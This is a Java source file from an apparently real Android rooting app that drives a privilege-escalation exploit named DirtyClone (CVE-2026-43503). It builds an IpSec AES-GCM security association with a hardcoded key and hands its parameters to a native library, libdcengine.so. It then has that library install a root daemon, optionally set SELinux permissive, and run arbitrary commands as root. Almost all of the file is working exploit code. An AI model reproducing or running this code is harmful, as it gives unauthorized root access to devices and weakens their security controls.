package dw.root;

import android.content.Context;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;

import java.io.File;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;

/**
 * DirtyClone (CVE-2026-43503) front-end.
 *
 * The original CLI launches a Java broker through /system/bin/app_process to
 * obtain an IpSecManager SA. Some vendor firmwares (e.g. Samsung Android 11)
 * abort app_process when it is started from the shell domain, so the APK
 * creates the AES-GCM ESP-in-UDP SA directly in its own process and passes the
 * resulting port/SPI/sender-port to libdcengine.so via DC_SA_* environment
 * variables.
 */
final class DirtyCloneEngine {

    // Same key as dirtyclone-cli's SaBroker.GRO_KEY (salt + AES-128 key).
    private static final byte[] GRO_KEY = new byte[] {
            0x53,0x48,0x49,0x46,0x54,0x5f,0x4b,0x45,0x59,0x5f,
            0x50,0x4f,0x43,0x21,0x21,0x21,(byte)0xca,(byte)0xfe,(byte)0xba,(byte)0xbe
    };

    private DirtyCloneEngine() {}

    static int run(Context ctx, IReporter rep, String cmd, boolean permissive, boolean connectOnly) throws Exception {
        if (Build.VERSION.SDK_INT < 28) {
            rep.report("DirtyClone needs Android 9+ (IpSecManager)\n");
            return 2;
        }
        File bin = new File(ctx.getApplicationInfo().nativeLibraryDir, "libdcengine.so");
        if (!bin.exists()) { rep.report("libdcengine.so missing\n"); return 2; }

        if (connectOnly) {
            List<String> run = baseArgs(bin, permissive);
            run.add("-C"); run.add("-c");
            run.add(cmd == null || cmd.trim().isEmpty() ? "id; getenforce; uname -r" : cmd);
            return ExploitRunner.runProcess(run, rep, null);
        }

        IpSecManager ipsec = (IpSecManager) ctx.getSystemService(Context.IPSEC_SERVICE);
        if (ipsec == null) { rep.report("IpSecManager unavailable\n"); return 2; }
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecTransform transform = null;
        try {
            encap = ipsec.openUdpEncapsulationSocket();
            InetAddress lo = InetAddress.getByName("127.0.0.1");
            spi = ipsec.allocateSecurityParameterIndex(lo);
            int senderPort;
            try (DatagramSocket s = new DatagramSocket(0, lo)) {
                senderPort = s.getLocalPort();
            }
            transform = new IpSecTransform.Builder(ctx)
                    .setAuthenticatedEncryption(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128))
                    .setIpv4Encapsulation(encap, senderPort)
                    .buildTransportModeTransform(lo, spi);

            Map<String, String> env = new HashMap<>();
            env.put("DC_SA_PORT", String.valueOf(encap.getPort()));
            env.put("DC_SA_SPI", String.format(Locale.US, "%08x", spi.getSpi()));
            env.put("DC_SA_SENDER", String.valueOf(senderPort));
            rep.report("DirtyClone: SA encap=" + encap.getPort() + " spi=0x"
                    + Integer.toHexString(spi.getSpi()) + " sender=" + senderPort + "\n");

            // Install / ensure the init relay + root daemon.
            List<String> install = baseArgs(bin, permissive);
            install.add("-S");
            int rc = ExploitRunner.runProcess(install, rep, env);
            if (rc != 0) {
                rep.report("dc install (-S) failed rc=" + rc + "\n");
                return rc;
            }
            List<String> run = baseArgs(bin, permissive);
            run.add("-C"); run.add("-c");
            run.add(cmd == null || cmd.trim().isEmpty() ? "id; getenforce; uname -r" : cmd);
            return ExploitRunner.runProcess(run, rep, null);
        } finally {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encap != null) encap.close(); } catch (Throwable ignored) {}
        }
    }

    private static List<String> baseArgs(File bin, boolean permissive) {
        List<String> args = new ArrayList<>();
        args.add(bin.getAbsolutePath());
        args.add("-v");
        if (permissive) args.add("-z");
        return args;
    }
}
